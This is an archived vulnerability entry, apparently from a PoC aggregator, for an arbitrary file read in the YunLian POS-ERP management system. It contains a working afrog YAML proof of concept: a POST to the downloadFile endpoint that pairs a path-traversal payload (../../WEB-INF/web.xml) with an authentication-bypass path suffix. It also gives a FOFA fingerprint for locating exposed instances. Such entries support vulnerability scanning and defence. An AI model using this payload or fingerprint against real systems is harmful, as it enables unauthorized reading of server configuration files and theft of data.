---
title: 'yunlian-pos-erp-downloadfile-fileread: YunLian POS-ERP DownloadFile Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: YunLian POS-ERP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yunlian-pos-erp-downloadfile-fileread.yaml
biupoc_url: https://poc.biu.life/ti/7GfLvTl-p4qlEZreoPQf8MicZirgqTRTzb9rg5elo4tDKB0kya9MhO7a-tAp2z1AgUnqdWSTxQjNnqeU7G8MuB85y3asX5lxdMwktF1cdcrqaMIqWM1vttv7LIZZ9pcUKQ
references:
- https://github.com/oLy0/Vulnerability/blob/main/wpoc/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FdownloadFile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3539554.html
- https://github.com/Nriver/wy876-POC
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://www.6cloudtech.com/portal/article/index/id/1470.html
- https://axsec.blog.csdn.net/article/details/144536619
---

# yunlian-pos-erp-downloadfile-fileread: YunLian POS-ERP DownloadFile Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7GfLvTl-p4qlEZreoPQf8MicZirgqTRTzb9rg5elo4tDKB0kya9MhO7a-tAp2z1AgUnqdWSTxQjNnqeU7G8MuB85y3asX5lxdMwktF1cdcrqaMIqWM1vttv7LIZZ9pcUKQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：YunLian POS-ERP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

YunLian POS-ERP Management System downloadFile interface has an arbitrary file read vulnerability.An attacker can read arbitrary files by sending a specially crafted POST request.FOFA: title="Powered By chaosZ"

## PoC

```yaml
id: yunlian-pos-erp-downloadfile-fileread
info:
  name: YunLian POS-ERP DownloadFile Arbitrary File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |
    YunLian POS-ERP Management System downloadFile interface has an arbitrary file read vulnerability.
    An attacker can read arbitrary files by sending a specially crafted POST request.
    FOFA: title="Powered By chaosZ"
  reference:
    - https://github.com/wy876/POC/blob/main/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FdownloadFile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: yunlian,lfi,fileread
  created: 2024/12/31

rules:
  r0:
    request:
      method: POST
      path: /admin/file!download.action;admin!login.action
      body: downloadFile=../../WEB-INF/web.xml
    expression: response.status == 200 && response.body.bcontains(b'<web-app') && response.body.bcontains(b'</web-app>')
expression: r0()
```

独立文件：[`pocs/2025/2025_yunlian-pos-erp-downloadfile-fileread-yunlian-pos-erp-downloadfile-arbitrary-file-read.yaml`](../../pocs/2025/2025_yunlian-pos-erp-downloadfile-fileread-yunlian-pos-erp-downloadfile-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yunlian-pos-erp-downloadfile-fileread.yaml
- https://github.com/oLy0/Vulnerability/blob/main/wpoc/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FdownloadFile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3539554.html
- https://github.com/Nriver/wy876-POC
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://www.6cloudtech.com/portal/article/index/id/1470.html
- https://axsec.blog.csdn.net/article/details/144536619
